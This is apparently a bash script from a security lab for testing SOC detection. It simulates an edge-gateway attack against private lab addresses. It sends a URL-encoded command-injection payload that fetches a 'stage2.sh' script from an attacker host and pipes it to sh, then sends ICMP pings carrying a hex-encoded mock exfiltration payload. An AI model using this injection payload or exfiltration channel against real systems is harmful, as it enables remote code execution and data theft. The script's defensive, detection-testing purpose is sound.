#!/bin/bash
set -e

DC_IP="172.20.20.10"
WEB_TARGET="172.20.20.20"
KALI_IP="172.20.10.100"

echo "========================================================================"
echo " [SCENARIO 6] Modern Edge Gateway / VPN Zero-Day Simulation"
echo " (Ivanti / Palo Alto PAN-OS Command Injection & Bypass Pattern)"
echo " MITRE ATT&CK: T1190 (Exploit Public App) & T1048 (Exfiltration)"
echo "========================================================================"

echo "[*] Step 1: Crafting anomalous HTTP request mimicking perimeter bypass..."
# Simulates path traversal / URI encoding trick combined with command injection
EXPLOIT_URI="/?host=127.0.0.1%3Bcurl%20-s%20http%3A%2F%2F$KALI_IP%3A8000%2Fstage2.sh%7Csh"

echo "[*] Sending payload to corporate gateway target ($WEB_TARGET)..."
curl -s "http://$WEB_TARGET$EXPLOIT_URI" > /dev/null || true

echo ""
echo "[*] Step 2: Testing exfiltration channel via DNS / ICMP tunnels..."
# Adversaries frequently use ICMP payloads or high-frequency DNS requests to bypass standard egress proxies
ping -c 3 -p "73656372657464617461" $DC_IP > /dev/null 2>&1 || true
echo "[+] Exfiltration probe packet generated with encoded hex payload."

echo ""
echo "[+] Scenario 6 Complete. Check Blue SOC Dashboard (:8443)!"
